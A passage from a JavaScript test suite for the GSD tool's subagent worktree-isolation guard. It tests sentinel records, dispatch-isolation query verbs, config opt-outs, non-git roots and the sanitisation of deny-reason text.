    // the rejection tests above would then be the ones to revisit.
    const dir = createTempProject('gsd-2486-force-divergence-');
    t.after(() => cleanup(dir));
    const dispatched = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--force-isolation', 'none'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(dispatched.success, true, dispatched.error);
    assert.equal(dispatched.output.trim(), 'none', 'force is honoured on the recording verb');

    const inspected = runGsdTools(
      ['query', 'inspect-dispatch-isolation', '--raw'],
      dir,
      isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } }),
    );
    assert.equal(inspected.success, true, inspected.error);
    assert.equal(
      inspected.output.trim(),
      'harness-worktree',
      'inspection reports the DECLARED capability, which is what the two would disagree on',
    );
  });

  // #2486 review, Minor 5: asserting inspection against a HANDWRITTEN key list
  // does not test parity at all — changing the recording verb's JSON
  // independently would leave it green. Compare against the real thing.
  test('--json shape matches the recording verb, compared against its actual output', (t) => {
    const inspectDir = createTempProject('gsd-2486-inspect-json-');
    const dispatchDir = createTempProject('gsd-2486-dispatch-json-');
    t.after(() => cleanup(inspectDir));
    t.after(() => cleanup(dispatchDir));

    const inspected = runGsdTools(
      ['query', 'inspect-dispatch-isolation', '--json'],
      inspectDir,
      isolatedEnv({ home: inspectDir, override: { GSD_RUNTIME: 'cursor' } }),
    );
    assert.equal(inspected.success, true, inspected.error);
    const inspectedJson = JSON.parse(inspected.output);

    // Separate project dir: the recording verb writes a sentinel, and the
    // inspection assertion below must not be able to see it.
    const dispatched = runGsdTools(
      ['query', 'dispatch-isolation', '--json'],
      dispatchDir,
      isolatedEnv({ home: dispatchDir, override: { GSD_RUNTIME: 'cursor' } }),
    );
    assert.equal(dispatched.success, true, dispatched.error);
    const dispatchedJson = JSON.parse(dispatched.output);

    assert.deepEqual(
      Object.keys(inspectedJson).sort(),
      Object.keys(dispatchedJson).sort(),
      'consumers written against the recording verb JSON must be able to switch verbatim',
    );
    assert.deepEqual(
      inspectedJson,
      dispatchedJson,
      'same runtime, same declared capability — every field must agree, not just the key set',
    );
    assert.equal(inspectedJson.runtime, 'cursor');
    assert.equal(inspectedJson.isolation, 'harness-worktree');
    assert.equal(fs.existsSync(sentinelFile(inspectDir)), false, 'no sentinel from a --json inspection either');
    assert.equal(fs.existsSync(sentinelFile(dispatchDir)), true, 'control: the recording verb DID write one');
  });

  // #2486 review, Minor 5 (second half): the registry parity test compares raw
  // isolation only, so it never exercises the orchestrator `exec` branch that
  // --cwd-target populates. Compare the full JSON there too.
  test('parity holds on the orchestrator exec branch (--cwd-target), not just raw isolation', (t) => {
    const inspectDir = createTempProject('gsd-2486-inspect-cwd-');
    const dispatchDir = createTempProject('gsd-2486-dispatch-cwd-');
    t.after(() => cleanup(inspectDir));
    t.after(() => cleanup(dispatchDir));

    const inspected = runGsdTools(
      ['query', 'inspect-dispatch-isolation', '--json', '--cwd-target', 'wt'],
      inspectDir,
      isolatedEnv({ home: inspectDir, override: { GSD_RUNTIME: 'codex' } }),
    );
    assert.equal(inspected.success, true, inspected.error);
    const dispatched = runGsdTools(
      ['query', 'dispatch-isolation', '--json', '--cwd-target', 'wt'],
      dispatchDir,
      isolatedEnv({ home: dispatchDir, override: { GSD_RUNTIME: 'codex' } }),
    );
    assert.equal(dispatched.success, true, dispatched.error);

    const inspectedJson = JSON.parse(inspected.output);
    assert.deepEqual(
      inspectedJson,
      JSON.parse(dispatched.output),
      'the exec branch must resolve identically on both verbs',
    );
    assert.equal(inspectedJson.isolation, 'orchestrator-worktree', 'precondition: codex is the orchestrator-worktree case');
    assert.ok(inspectedJson.exec, 'precondition: this branch actually populates exec, so the comparison means something');
  });
});

// ─── #3582: cold tree (no gsd-core/bin/lib/*.cjs) — self-heal surfacing ────
//
// gsd-core/bin/lib/*.cjs are tsc build artifacts (ADR-457), gitignored and
// absent on a raw plugin-marketplace / git-clone install that never ran
// `npm run build:lib`. Before #3582, resolveRegistryIsolation's
// require('../gsd-core/bin/lib/runtime-name-policy.cjs') threw a bare
// "Cannot find module", which resolveIsolationState's catch folded into the
// SAME generic "could not read or resolve ... configuration" reason as an
// unreadable config.json (row 8/12 above) — a misreport of a completely
// different failure (#3050 lesson). The fix: resolveRegistryIsolation now
// calls ensureRuntimeBuild() first; a RuntimeBuildError surfaces its own
// actionable message instead. Simulated hermetically via a fixture install
// tree that copies hooks/ + the seam module but never gsd-core/bin/lib/ or
// tsconfig.build.json (tests/helpers/cold-runtime-lib-fixture.cjs) — the
// REAL gsd-core/bin/lib/ is never touched.
describe('gsd-agent-isolation-guard.js: #3582 cold tree — RuntimeBuildError surfaces distinctly', () => {
  const { buildColdInstallTree } = require('./helpers/cold-runtime-lib-fixture.cjs');

  test('missing compiled runtime library -> DENY (fail-closed) with the seam\'s own actionable message, not the generic config-unreadable text', (t) => {
    const cold = buildColdInstallTree();
    t.after(cold.cleanup);
    const project = mkProject('gsd-aig-cold-');
    t.after(() => cleanup(project));
    writeConfig(project, JSON.stringify({ runtime: 'claude' }));

    const env = { ...process.env };
    delete env.GSD_RUNTIME;
    const r = runHookSeam(path.join(cold.hooksDir, 'gsd-agent-isolation-guard.js'), [], {
      input: JSON.stringify(agentPayload()),
      cwd: project,
      env,
    });
    const result = toLegacyResult(r);
    assert.equal(result.status, 2, `expected fail-closed DENY; stdout: ${result.stdout} stderr: ${result.stderr}`);
    const out = JSON.parse(result.stdout);
    assert.equal(out.decision, 'block');
    // Typed reason code (CONTRIBUTING.md "Prohibited: Raw Text Matching on
    // Test Outputs" — assert the stable code, not the free-form `reason`
    // prose). RUNTIME_BUILD_FAILED and CONFIG_UNREADABLE are distinct codes,
    // so this equality check itself proves the build failure is NOT
    // misreported as the generic unreadable-config case (rows 8/12 above).
    assert.equal(out.reason_code, REASON_CODE.RUNTIME_BUILD_FAILED);
    // `reason` remains free-form operator-facing text — not asserted here.
    assert.equal(typeof out.reason, 'string');
    assert.ok(out.reason.length > 0);
  });
});

// ─── #3972: the guard's sentinel-absent fallback shares the opt-out ladder ───
// The guard's own config read was flat-root, so a workstream-LOCAL
// use_worktrees=false was invisible to it: with no sentinel present (fresh
// checkout) the fallback denied the sequential dispatch the config
// explicitly allowed. The ladder now lives in planning-workspace and both
// the resolver and the guard consume it.
describe('guard fallback — worktreesOptedOut ladder (#3972)', () => {
  function wsFixture(rootCfg, wsCfg) {
    const dir = createTempDir('gsd-3972-guard-');
    fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
    fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify(rootCfg));
    fs.writeFileSync(path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json'), JSON.stringify(wsCfg));
    // #4734: a real repository HEAD. Production GSD workspaces are git repos;
    // without this the fallback's new definitive-no-repository degrade — not
    // the ladder — would answer the "no opt-out" pin below.
    const gitOpts = { cwd: dir, timeoutMs: GIT_FIXTURE_TIMEOUT_MS };
    gitOrThrow(['init'], gitOpts);
    gitOrThrow(['config', 'user.email', 'test@test.com'], gitOpts);
    gitOrThrow(['config', 'user.name', 'Test'], gitOpts);
    gitOrThrow(['commit', '--allow-empty', '-m', 'initial commit'], gitOpts);
    return dir;
  }

  test('#3972: a workstream-local use_worktrees=false opts the fallback out', (t) => {
    const dir = wsFixture({ runtime: 'claude' }, { runtime: 'claude', workflow: { use_worktrees: false } });
    t.after(() => cleanup(dir));
    assert.equal(fs.existsSync(sentinelFile(dir)), false, 'fixture: sentinel absent — the fallback is under test');
    const r = runHook(agentPayload(), dir, { GSD_WORKSTREAM: 'alpha' });
    assert.equal(r.status, 0,
      `#3972: the workstream opted out — the sentinel-absent fallback must allow; got stdout=${r.stdout}`);
  });

  test('#3972: a root-only opt-out under a workstream also allows (the #3963 shape, guard side)', (t) => {
    const dir = wsFixture({ runtime: 'claude', workflow: { use_worktrees: false } }, { runtime: 'claude' });
    t.after(() => cleanup(dir));
    const r = runHook(agentPayload(), dir, { GSD_WORKSTREAM: 'alpha' });
    assert.equal(r.status, 0, 'the inherited root opt-out must reach the fallback too');
  });

  test('#3972: no opt-out anywhere still denies (unchanged)', (t) => {
    const dir = wsFixture({ runtime: 'claude' }, { runtime: 'claude' });
    t.after(() => cleanup(dir));
    const r = runHook(agentPayload(), dir, { GSD_WORKSTREAM: 'alpha' });
    assert.equal(r.status, 2, 'the guard must keep demanding the harness flag when nothing opted out');
  });
});

describe('worktreesOptedOut — ladder unit semantics (#3972)', () => {
  const { worktreesOptedOut } = require('../gsd-core/bin/lib/planning-workspace.cjs');

  test('scoped own-key wins; root inherited only under the ws gate; strict === false', (t) => {
    const dir = createTempDir('gsd-3972-unit-');
    t.after(() => cleanup(dir));
    fs.mkdirSync(path.join(dir, '.planning', 'workstreams', 'alpha'), { recursive: true });
    const root = path.join(dir, '.planning', 'config.json');
    const ws = path.join(dir, '.planning', 'workstreams', 'alpha', 'config.json');
    const prev = process.env['GSD_WORKSTREAM'];
    t.after(() => { if (prev === undefined) delete process.env['GSD_WORKSTREAM']; else process.env['GSD_WORKSTREAM'] = prev; });

    fs.writeFileSync(ws, JSON.stringify({ workflow: { use_worktrees: false } }));
    process.env['GSD_WORKSTREAM'] = 'alpha';
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), true, 'scoped own false');

    fs.writeFileSync(ws, JSON.stringify({ workflow: { use_worktrees: true } }));
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), false, 'scoped own true wins over any root');

    fs.writeFileSync(ws, JSON.stringify({ runtime: 'claude' }));
    fs.writeFileSync(root, JSON.stringify({ workflow: { use_worktrees: false } }));
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), true, 'root false inherited under the ws gate');

    delete process.env['GSD_WORKSTREAM'];
    // Without a workstream, planningDir IS the flat root — the root's own key
    // is the scoped read (the plain-project opt-out), so this answers true.
    // The no-cross-inheritance contract (a GSD_PROJECT-scoped dir ignoring the
    // flat root) is pinned by the resolver-level #3963 boundary test.
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), true, 'no ws: the root config IS the effective config');

    fs.writeFileSync(ws, JSON.stringify({ workflow: { use_worktrees: 'false' } }));
    process.env['GSD_WORKSTREAM'] = 'alpha';
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), false, 'string "false" never coerces');

    fs.writeFileSync(ws, '{ malformed');
    assert.equal(worktreesOptedOut(stubProjectContext(dir)), true, 'unreadable scoped config falls to the root view under the gate');
  });
});

describe('hooks/lib/isolation-deny-reason.js — sanitizeForReason (#4594 F2/F5/F6)', () => {
  test('boundary: 63 chars is not truncated', () => {
    const value = 'a'.repeat(63);
    assert.equal(sanitizeForReason(value), value);
    assert.equal(REASON_INTERPOLATION_MAX_LEN, 64);
  });

  test('boundary: exactly 64 chars (the limit) is NOT truncated', () => {
    const value = 'a'.repeat(64);
    assert.equal(sanitizeForReason(value), value);
    assert.equal(sanitizeForReason(value).includes('…'), false);
  });

  test('boundary: 65 chars is truncated to 64 chars plus an ellipsis', () => {
    const value = 'a'.repeat(65);
    const result = sanitizeForReason(value);
    assert.equal(result, `${'a'.repeat(64)}…`);
    assert.equal(result.length, 65);
  });

  test('F6: strips Unicode line/paragraph separators (U+2028/U+2029)', () => {
    assert.equal(sanitizeForReason('before after'), 'beforeafter');
    assert.equal(sanitizeForReason('before after'), 'beforeafter');
  });

  test('F6: strips bidi override/isolate control characters (U+202A-U+202E, U+2066-U+2069)', () => {
    assert.equal(sanitizeForReason('‮evil‬'), 'evil');
    assert.equal(sanitizeForReason('‪evil‫‭'), 'evil');
    assert.equal(sanitizeForReason('⁦evil⁧⁨⁩'), 'evil');
  });

  test('empty/non-string values render "(none)"', () => {
    assert.equal(sanitizeForReason(''), '(none)');
    assert.equal(sanitizeForReason(null), '(none)');
    assert.equal(sanitizeForReason(undefined), '(none)');
  });

  test('describeSentinelDiscard consumes the {sentinel, dispatch} shape from buildSentinelDiscard (#4594 F3)', () => {
    const discard = {
      sentinel: { phase: '03', plan: '03-02-hardening' },
      dispatch: { phase: '03', plan: '07-01-x' },
    };
    const message = describeSentinelDiscard(discard);
    assert.match(message, /sentinel phase="03" plan="03-02-hardening"/);
    assert.match(message, /dispatch phase="03" plan="07-01-x"/);
  });
});

// ─── #4734: a project root that is not a git repository ──────────────────────

describe('gsd-agent-isolation-guard.js: #4734 — a non-git project root is never demanded worktree isolation', () => {
  // The bug's world: `.planning/` at the root of a directory that is NOT a
  // git repository (a multi-repo workspace). `git rev-parse HEAD` exits 128 —
  // git's definitive answer that no repository exists here — so a harness
  // worktree can never be created and the fallback must degrade to 'none'
  // instead of demanding the flag and blocking every dispatch.
  function mkNonGitProject(prefix) {
    const dir = createTempDir(prefix);
    fs.mkdirSync(path.join(dir, '.planning'), { recursive: true });
    writeConfig(dir, JSON.stringify({ runtime: 'claude' }));
    return dir;
  }

  function mkGitProject(prefix) {
    // Mirror of mkNonGitProject with a real repository HEAD — the positive
    // control proving the git check, not something else, drives the degrade.
    const dir = createFixture({ prefix, planning: true, git: true, projectDoc: false });
    writeConfig(dir, JSON.stringify({ runtime: 'claude' }));
    return dir;
  }

  test('no sentinel (fallback path) + registry harness-worktree + non-git root → ALLOW a flag-less dispatch', (t) => {
    const project = mkNonGitProject('gsd-aig-4734-nogit-');
    t.after(() => cleanup(project));
    const r = runHook(agentPayload(), project);
    assert.equal(r.status, 0, `stdout: ${r.stdout} stderr: ${r.stderr}`);
    assert.equal(r.stdout, '', 'an allowed dispatch must not write a block decision');
  });

  test('stale sentinel lying "none" + non-git root → the fallback re-derives and still allows', (t) => {
    const project = mkNonGitProject('gsd-aig-4734-nogit-stale-');
    t.after(() => cleanup(project));
    writeSentinel(project, { isolation: 'none', writtenAt: Date.now() - (SENTINEL_STALE_MS + 60000) });
    const r = runHook(agentPayload(), project);
    assert.equal(r.status, 0, `stdout: ${r.stdout} stderr: ${r.stderr}`);
  });

  test('positive control: the same shape in a git-inited root still DENIES (the repository is the differentiator)', (t) => {
    const project = mkGitProject('gsd-aig-4734-git-');
    t.after(() => cleanup(project));
    const r = runHook(agentPayload(), project);
    assert.equal(r.status, 2, `stdout: ${r.stdout} stderr: ${r.stderr}`);
    assert.equal(JSON.parse(r.stdout).decision, 'block');
  });

  test('#4734 scope: a FRESH sentinel still governs a non-git root — the fix is fallback-only', (t) => {
    // The sentinel-fresh path carries the workflow's own confirmed decision;
    // with the base-check degrade (#4734a) that decision is made where git is
    // actually consulted. The guard does not second-guess it here.
    const project = mkNonGitProject('gsd-aig-4734-nogit-fresh-');
    t.after(() => cleanup(project));
    writeSentinel(project, { isolation: 'harness-worktree', harnessFlag: 'isolation="worktree"' });
    const r = runHook(agentPayload(), project);
    assert.equal(r.status, 2, `stdout: ${r.stdout} stderr: ${r.stderr}`);
    assert.equal(JSON.parse(r.stdout).decision, 'block');
  });
});

describe('gsd-agent-isolation-guard.js: #5682 — interleaved per-dispatch records (in-process, real record-dispatch-isolation writer)', () => {
  const guardModule = require('../hooks/gsd-agent-isolation-guard.js');
  const FLAG = 'isolation="worktree"';
  const A = { phase: '21', plan: '21-13' };
  const B = { phase: '23', plan: '23-15' };
  let project;
  let savedGsdRuntime;

  before(() => {
    savedGsdRuntime = process.env.GSD_RUNTIME;
    delete process.env.GSD_RUNTIME;
    project = mkProject('gsd-aig-5682-');
    writeConfig(project, JSON.stringify({ runtime: 'claude' }));
  });
  after(() => {
    cleanup(project);
    if (savedGsdRuntime === undefined) delete process.env.GSD_RUNTIME;
    else process.env.GSD_RUNTIME = savedGsdRuntime;
  });

  function record(args) {
    const result = runGsdTools(['record-dispatch-isolation', ...args], project);
    assert.ok(result.success, `record-dispatch-isolation failed: ${result.error}`);
    assert.equal(JSON.parse(result.output).recorded, true);
  }

  test('#5682: two orchestrators interleaving records each get their own isolation decision from the guard', () => {
    record(['--isolation', 'none', '--phase', A.phase, '--plan', A.plan]);
    record(['--isolation', 'harness-worktree', `--harness-flag=${FLAG}`, '--phase', B.phase, '--plan', B.plan]);
    const clock = { now: () => readSentinelRaw(project).written_at + 1 };

    const forA = guardModule.resolveIsolationState(project, { clock, dispatchIds: A });
    assert.equal(forA.isolation, 'none', 'A\'s recorded sequential decision still governs its own flag-less dispatch');
    assert.equal(forA.sentinelDiscarded, null, 'A\'s record was consulted, not discarded');

    const forB = guardModule.resolveIsolationState(project, { clock, dispatchIds: B });
    assert.equal(forB.isolation, 'harness-worktree', 'B\'s dispatch still requires the harness flag');
    assert.equal(forB.harnessFlag, FLAG);
    assert.equal(forB.sentinelDiscarded, null);
  });
});

// #4561 — three dispatch sites compute a degrade the resolver cannot re-derive
// (the single-agent orchestrator-worktree fallback in
// references/dispatch-isolation-gate.md, the #2474 per-plan submodule
// intersection in per-plan-worktree-gate.md, execute-plan.md's Pattern B) and
// record it with `--force-isolation none`. Pre-fix, ANY later plain query in
// the same run — the orchestrator's own `--json` harnessFlag read, a
// subagent's gsd_run traffic, a wave transition — re-persisted the host
// capability over that record, and the guard denied the sequential dispatch
// the degrade had mandated. The resolver now HOLDS a fresh, in-scope `none`
// record on a plain query instead of racing the shell for the file. Every
// test drives the real CLI (runGsdTools) and reads the sentinel it wrote.
describe('#4561 — a plain re-query holds a fresh shell-computed `none` degrade instead of clobbering it', () => {
  const env = (dir) => isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude' } });

  function shellDegradesToNone(dir, scopeArgs = []) {
    // The per-plan gate's re-record shape: the shell decided `none` where the
    // resolver cannot see why, and pushes it through the single write path.
    const r = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', ...scopeArgs, '--force-isolation', 'none'],
      dir,
      env(dir),
    );
    assert.equal(r.success, true, r.error);
    assert.equal(readSentinelRaw(dir).isolation, 'none', 'precondition: the forced degrade is on disk');
    return readSentinelRaw(dir).written_at;
  }

  test('an UNSCOPED plain re-query (a subagent\'s gsd_run traffic) leaves the forced `none` record untouched', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    const writtenAt = shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);

    const requery = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);

    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', 'the forced degrade must survive a plain re-query');
    assert.equal(sentinel.harness_flag, null);
    assert.equal(sentinel.plan, 'plan-a', 'the record is held as-is — not rewritten with the query\'s (absent) scope');
    assert.equal(sentinel.phase, '7');
    assert.equal(sentinel.written_at, writtenAt, 'held means NOT rewritten: the timestamp must not refresh, or a polling re-query could keep a degrade alive forever');
  });

  test('stdout REPORTS the held `none` — raw prints it, and --json marks it held with no harness flag or exec', (t) => {
    // #4904 / #5254: "the query's stdout reports the held
    // value". The guard and the workflow read one decision; the dispatch
    // sites tell a held `none` from a declared one by `held`.
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    const writtenAt = shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);

    const raw = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env(dir));
    assert.equal(raw.success, true, raw.error);
    assert.equal(raw.output.trim(), 'none');

    const json = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '7'], dir, env(dir));
    assert.equal(json.success, true, json.error);
    const parsed = JSON.parse(json.output);
    assert.equal(parsed.isolation, 'none');
    assert.equal(parsed.held, true);
    assert.equal(parsed.harnessFlag, null, 'a held `none` carries no flag, exactly like a forced one');
    assert.equal(parsed.exec, null);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none', 'and the record is still held after both reads');
    assert.equal(sentinel.written_at, writtenAt, 'reporting the hold writes nothing');
  });

  test('a query that is NOT holding reports the capability with held:false — a resolver-owned or out-of-scope record is not reported as held', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);
    // A different plan is out of scope, so this query writes rather than holds.
    const other = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '7', '--plan', 'plan-b'], dir, env(dir));
    assert.equal(other.success, true, other.error);
    const parsed = JSON.parse(other.output);
    assert.equal(parsed.isolation, 'harness-worktree');
    assert.equal(parsed.held, false);
    assert.equal(parsed.harnessFlag, 'isolation="worktree"');
  });

  test('the descriptor read (inspect-dispatch-isolation) is never reached by a hold — it answers the host\'s flag while the record stays `none`', (t) => {
    // executor-isolation-dispatch.md reads harnessFlag/exec from the inspect
    // verb, because another plan's plan-scoped degrade is held by any query
    // that names no plan, and would otherwise null the flag for the wave.
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    const writtenAt = shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);
    const r = runGsdTools(['query', 'inspect-dispatch-isolation', '--json'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const parsed = JSON.parse(r.output);
    assert.equal(parsed.isolation, 'harness-worktree');
    assert.equal(parsed.harnessFlag, 'isolation="worktree"');
    assert.equal(parsed.held, false);
    assert.equal(readSentinelRaw(dir).written_at, writtenAt, 'and inspection leaves the held record alone');
  });

  test('a plain re-query naming the SAME phase (execute-phase\'s own resolve) holds a plan-scoped record — an omitted identifier is unconstrained', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);

    const r = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '7'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'none');
    assert.equal(sentinel.plan, 'plan-a');
  });

  test('a plain re-query naming a DIFFERENT plan still writes — a fresh record for the next plan is not held hostage by the last plan\'s degrade', (t) => {
    // per-plan-worktree-gate.md: "a plan-level submodule degrade elsewhere in
    // the wave could leave a stale `none` sentinel that a LATER, genuinely
    // harness-worktree plan's own dispatch could be misread against."
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--plan', 'plan-b'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
    assert.equal(sentinel.plan, 'plan-b');
    assert.equal(sentinel.phase, '7');
  });

  test('a plain query naming a phase over an UNSCOPED `none` record writes — a scoped request is a new record for that scope, not a re-read of somebody else\'s', (t) => {
    // execute-plan.md's Pattern B records `none` with no identifiers. A later
    // execute-phase resolve for phase 7 is a different workflow's record.
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir);
    assert.equal(readSentinelRaw(dir).phase, null);

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.equal(sentinel.phase, '7');
  });

  test('a FORCED record always writes — the shell can widen its own degrade back to the capability', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir, ['--phase', '7']);

    const r = runGsdTools(
      ['query', 'dispatch-isolation', '--raw', '--phase', '7', '--force-isolation', 'harness-worktree'],
      dir,
      env(dir),
    );
    assert.equal(r.success, true, r.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  test('a STALE `none` record is not held — a plain query past the reader\'s freshness window records the capability again (nothing is permanently sticky)', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    // A fixed epoch (2001-09-09T01:46:40Z), so the fixture and the assertion
    // read no clock (RULESET.TESTS.no-timing-assertion). readSentinelAt holds
    // it fresh only for a now within [epoch - 5 s, epoch + SENTINEL_STALE_MS),
    // a window in 2001, so it is stale under any clock this suite runs on; and
    // "rewritten" compares with the fixture's own stamp, not a window around
    // the host's wall clock.
    const staleWrittenAt = 1_000_000_000_000;
    writeSentinel(dir, { isolation: 'none', writtenAt: staleWrittenAt });

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.ok(sentinel.written_at > staleWrittenAt, 'freshly rewritten, not the held stale record');
  });

  test('a MALFORMED sentinel is not held — a plain query overwrites it with a well-formed record', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    fs.mkdirSync(path.dirname(sentinelFile(dir)), { recursive: true });
    fs.writeFileSync(sentinelFile(dir), '{ this is not valid json');

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    assert.equal(readSentinelRaw(dir).isolation, 'harness-worktree');
  });

  test('a fresh run with NO sentinel records the natural capability exactly as before', (t) => {
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    assert.equal(fs.existsSync(sentinelFile(dir)), false, 'precondition: no sentinel');

    const r = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7'], dir, env(dir));
    assert.equal(r.success, true, r.error);
    const sentinel = readSentinelRaw(dir);
    assert.equal(sentinel.isolation, 'harness-worktree');
    assert.equal(sentinel.harness_flag, 'isolation="worktree"');
  });

  test('END TO END — after the shell\'s degrade and the orchestrator\'s own --json re-query, the guard ALLOWS the sequential dispatch the degrade mandated', (t) => {
    // The #4222-class failure on a producer #4232 does not reach: pre-fix the
    // --json re-query flipped the sentinel back to harness-worktree, and this
    // dispatch — correctly omitting the isolation kwarg — was denied (exit 2).
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify({ runtime: 'claude' }));
    shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);
    const requery = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', '7'], dir, env(dir));
    assert.equal(requery.success, true, requery.error);

    const r = runHook(
      agentPayload({ tool_input: { subagent_type: 'gsd-executor', description: 'Execute plan plan-a of phase 7' } }),
      dir,
      isolatedEnv({ home: dir }),
    );
    assert.equal(r.status, 0, `the degraded dispatch must be allowed — stdout: ${r.stdout} stderr: ${r.stderr}`);
  });

  test('an EMPTY --phase / --plan argument (the workflows\' `"${PHASE_NUMBER:-}"` expansion) names no scope — the record is held, not treated as a mismatching ""', (t) => {
    // executor-isolation-dispatch.md passes `--phase "${PHASE_NUMBER:-}"`, which
    // expands to an EMPTY argument when PHASE_NUMBER is unset. If "" counted as
    // a named identifier, "" !== held.phase would put every such query out of
    // scope and the hold would silently never fire on exactly the re-query it
    // exists for. The existing parser folds "" to null; this pins that.
    const dir = createTempProject('gsd-4561-hold-');
    t.after(() => cleanup(dir));
    shellDegradesToNone(dir, ['--phase', '7', '--plan', 'plan-a']);

    const r1 = runGsdTools(['query', 'dispatch-isolation', '--json', '--phase', ''], dir, env(dir));
    assert.equal(r1.success, true, r1.error);
    assert.equal(JSON.parse(r1.output).held, true, 'an empty --phase must not be read as a differing scope');
    assert.equal(JSON.parse(r1.output).isolation, 'none', 'and the held query answers with the held value');
    assert.equal(readSentinelRaw(dir).isolation, 'none');

    const r2 = runGsdTools(['query', 'dispatch-isolation', '--raw', '--phase', '7', '--plan', ''], dir, env(dir));
    assert.equal(r2.success, true, r2.error);
    assert.equal(readSentinelRaw(dir).plan, 'plan-a', 'an empty --plan must not be read as a differing scope');
  });

  // The shipped `Resolve ISOLATION` blocks, run as a dispatch site runs them.
  // A held `none` must send the site sequential (no FATAL), and the site must
  // still re-record it at its OWN scope: the guard reads the record at dispatch
  // time, and the held one can name another phase/plan or lapse before the
  // dispatch. A `none` that is NOT held is the host declaring no primitive and
  // must still fail closed.
  const GATE_SOURCES = [
    ['dispatch-isolation-gate.md', path.join(__dirname, '..', 'gsd-core', 'references', 'dispatch-isolation-gate.md')],
    ['executor-isolation-dispatch.md', path.join(__dirname, '..', 'gsd-core', 'workflows', 'execute-phase', 'steps', 'executor-isolation-dispatch.md')],
  ];
  const NO_BASH = process.platform === 'win32';
  const TOOLS = path.join(__dirname, '..', 'gsd-core', 'bin', 'gsd-tools.cjs');

  function resolveIsolationBlock(file) {
    const lines = splitLines(fs.readFileSync(file, 'utf8'));
    const heading = lines.findIndex((l) => l.startsWith('## Resolve ISOLATION'));
    assert.notEqual(heading, -1, `${file}: no "## Resolve ISOLATION" heading`);
    const open = lines.findIndex((l, i) => i > heading && l.trim() === '```bash');
    const close = lines.findIndex((l, i) => i > open && l.trim() === '```');
    assert.ok(open !== -1 && close !== -1, `${file}: no bash block under "Resolve ISOLATION"`);
    // The test supplies gsd_run itself.
    return lines.slice(open + 1, close).join('\n');
  }

  function runResolveBlock(dir, file, gsdRunDefinition, extraEnv = {}) {
    const script = path.join(dir, 'resolve-isolation.sh');
    fs.writeFileSync(script, [
      'set -u',
      gsdRunDefinition,
      'USE_WORKTREES=true; RUNTIME=claude; PHASE_NUMBER=7',
      resolveIsolationBlock(file),
      'printf "ISOLATION=%s\\nUSE_WORKTREES=%s\\n" "$ISOLATION" "$USE_WORKTREES"',
    ].join('\n'));
    // The blocks stop without the GSD_WS assignment their caller puts in front of them; no workstream here.
    const childEnv = isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_WS: '', ...extraEnv } });
